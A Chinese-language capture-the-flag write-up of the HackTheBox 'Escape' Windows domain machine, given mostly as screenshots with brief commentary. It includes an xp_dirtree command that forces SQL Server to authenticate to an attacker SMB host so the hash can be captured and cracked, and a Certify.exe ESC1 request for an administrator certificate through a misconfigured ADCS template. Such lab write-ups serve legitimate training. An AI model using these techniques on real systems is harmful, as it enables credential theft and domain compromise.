---
title: "HTB · Escape"
published: 2024-10-11T14:25:00.000+00:00
description: "值得关注的端口：389，445，1433，5985 smb发现这个东西： 发现sqlserver登录方式： 连接成功： 看了一圈儿，确实没东西了： 最后无奈看了wp，属实没想到，sqlserver也能玩儿relay： EXEC MASTER"
category: "HTB"
tags: ["Windows", "域渗透"]
draft: false
lang: zh_CN
---
## 端口扫描

![](./img-01.webp)

![](./img-02.webp)

![](./img-03.webp)

## 获取立足点

值得关注的端口：389，445，1433，5985

![](./img-04.webp)

smb发现这个东西：

![](./img-05.webp)

发现sqlserver登录方式：

![](./img-06.webp)

连接成功：

![](./img-07.webp)

看了一圈儿，确实没东西了：

![](./img-08.webp)

最后无奈看了wp，属实没想到，sqlserver也能玩儿relay：

![](./img-09.webp)

EXEC MASTER.sys.xp_dirtree '\10.10.16.12\test', 1, 1

![](./img-10.webp)

很快就破解了：

![](./img-11.webp)

可以直接登录winrm:

![](./img-12.webp)

![](./img-13.webp)

bloodhound:

无法分析出可用的路径：

![](./img-14.webp)

winpeass也没能发现什么有用的东西，看了一下wp，呐应该是思路的缺失了，查看sqlserver的日志文件：

![](./img-15.webp)

咋说呢，错误日志一般是不会记录错误密码的，但是会记录错误用户：

感觉还是有点缺乏想象力，这里应该是模仿用户输入错误了密码为用户名，导致日志被记录：

![](./img-16.webp)

是远程组的：

![](./img-17.webp)

登录看看：

![](./img-18.webp)

很好，bloodhound有局限，ADCS的相关内容其实也有了解，但是没想到这一点：

![](./img-19.webp)

ESC1：

.\Certify.exe request /ca:sequel.htb\sequel-DC-CA /template:UserAuthentication /altname:administrator

![](./img-20.webp)

复制出来，提取：

![](./img-21.webp)

获取hash:

![](./img-22.webp)